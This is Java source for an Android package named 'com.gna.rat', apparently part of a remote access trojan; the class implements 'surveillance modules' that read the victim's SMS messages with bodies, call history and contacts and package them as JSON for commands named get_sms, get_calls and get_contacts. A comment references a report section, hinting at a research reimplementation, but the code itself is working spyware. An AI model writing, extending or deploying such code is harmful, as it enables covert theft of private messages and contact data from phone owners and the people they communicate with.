package com.gna.rat;

import android.content.ContentResolver;
import android.content.Context;
import android.database.Cursor;
import android.net.Uri;
import android.provider.CallLog;
import android.provider.ContactsContract;
import android.provider.Telephony;

import org.json.JSONArray;
import org.json.JSONObject;

/**
 * The content-provider surveillance modules (report Section 4.4).
 *
 * SMS, call log and contacts are thin wrappers over the documented Android
 * providers: Telephony.Sms.CONTENT_URI, CallLog.Calls.CONTENT_URI and
 * ContactsContract. No exploit is involved; these need only the ordinary
 * runtime permissions.
 */
public final class Providers {

    private Providers() {
    }

    private static final int MAX_ROWS = 200;

    /** get_sms - list of messages with number, time and body. */
    public static JSONObject getSms(Context ctx, int limit) {
        JSONObject out = new JSONObject();
        JSONArray arr = new JSONArray();
        int cap = limit > 0 ? Math.min(limit, MAX_ROWS) : MAX_ROWS;
        try {
            ContentResolver cr = ctx.getContentResolver();
            Uri uri = Telephony.Sms.CONTENT_URI;
            Cursor c = cr.query(uri, null, null, null,
                    Telephony.Sms.DATE + " DESC");
            if (c != null) {
                int n = 0;
                while (c.moveToNext() && n < cap) {
                    JSONObject o = new JSONObject();
                    Json.put(o, "number", str(c, Telephony.Sms.ADDRESS));
                    Json.put(o, "body", str(c, Telephony.Sms.BODY));
                    long ts = c.getLong(c.getColumnIndexOrThrow(Telephony.Sms.DATE));
                    Json.put(o, "date", ts);
                    Json.put(o, "time", fmt(ts));
                    Json.put(o, "type", smsType(c.getInt(
                            c.getColumnIndexOrThrow(Telephony.Sms.TYPE))));
                    arr.put(o);
                    n++;
                }
                c.close();
            }
            Json.put(out, "count", arr.length());
            Json.put(out, "messages", arr);
        } catch (Throwable t) {
            Json.put(out, "error", String.valueOf(t.getMessage()));
        }
        return out;
    }

    /** get_calls - list of calls with number, type and duration. */
    public static JSONObject getCalls(Context ctx, int limit) {
        JSONObject out = new JSONObject();
        JSONArray arr = new JSONArray();
        int cap = limit > 0 ? Math.min(limit, MAX_ROWS) : MAX_ROWS;
        try {
            ContentResolver cr = ctx.getContentResolver();
            Cursor c = cr.query(CallLog.Calls.CONTENT_URI, null, null, null,
                    CallLog.Calls.DATE + " DESC");
            if (c != null) {
                int n = 0;
                while (c.moveToNext() && n < cap) {
                    JSONObject o = new JSONObject();
                    Json.put(o, "number", str(c, CallLog.Calls.NUMBER));
                    Json.put(o, "name", str(c, CallLog.Calls.CACHED_NAME));
                    Json.put(o, "duration", c.getLong(c.getColumnIndexOrThrow(
                            CallLog.Calls.DURATION)));
                    Json.put(o, "type", callType(c.getInt(c.getColumnIndexOrThrow(
                            CallLog.Calls.TYPE))));
                    long ts = c.getLong(c.getColumnIndexOrThrow(CallLog.Calls.DATE));
                    Json.put(o, "date", ts);
                    Json.put(o, "time", fmt(ts));
                    arr.put(o);
                    n++;
                }
                c.close();
            }
            Json.put(out, "count", arr.length());
            Json.put(out, "calls", arr);
        } catch (Throwable t) {
            Json.put(out, "error", String.valueOf(t.getMessage()));
        }
        return out;
    }

    /** get_contacts - contact provider export. */
    public static JSONObject getContacts(Context ctx) {
        JSONObject out = new JSONObject();
        JSONArray arr = new JSONArray();
        try {
            ContentResolver cr = ctx.getContentResolver();
            Cursor c = cr.query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                    null, null, null,
                    ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME + " ASC");
            if (c != null) {
                int n = 0;
                while (c.moveToNext() && n < MAX_ROWS) {
                    JSONObject o = new JSONObject();
                    Json.put(o, "name", str(c, ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME));
                    Json.put(o, "number", str(c, ContactsContract.CommonDataKinds.Phone.NUMBER));
                    Json.put(o, "type", str(c, ContactsContract.CommonDataKinds.Phone.TYPE));
                    arr.put(o);
                    n++;
                }
                c.close();
            }
            Json.put(out, "count", arr.length());
            Json.put(out, "contacts", arr);
        } catch (Throwable t) {
            Json.put(out, "error", String.valueOf(t.getMessage()));
        }
        return out;
    }

    private static String str(Cursor c, String col) {
        int i = c.getColumnIndex(col);
        if (i < 0 || c.isNull(i)) {
            return "";
        }
        String v = c.getString(i);
        return v == null ? "" : v;
    }

    private static String fmt(long ts) {
        if (ts <= 0) {
            return "";
        }
        return new java.text.SimpleDateFormat("yyyy-MM-dd HH:mm:ss",
                java.util.Locale.US).format(new java.util.Date(ts));
    }

    private static String smsType(int t) {
        switch (t) {
            case Telephony.Sms.MESSAGE_TYPE_INBOX:
                return "inbox";
            case Telephony.Sms.MESSAGE_TYPE_SENT:
                return "sent";
            case Telephony.Sms.MESSAGE_TYPE_DRAFT:
                return "draft";
            case Telephony.Sms.MESSAGE_TYPE_OUTBOX:
                return "outbox";
            case Telephony.Sms.MESSAGE_TYPE_FAILED:
                return "failed";
            default:
                return "unknown";
        }
    }

    private static String callType(int t) {
        switch (t) {
            case CallLog.Calls.INCOMING_TYPE:
                return "incoming";
            case CallLog.Calls.OUTGOING_TYPE:
                return "outgoing";
            case CallLog.Calls.MISSED_TYPE:
                return "missed";
            case CallLog.Calls.VOICEMAIL_TYPE:
                return "voicemail";
            case CallLog.Calls.REJECTED_TYPE:
                return "rejected";
            default:
                return "unknown";
        }
    }
}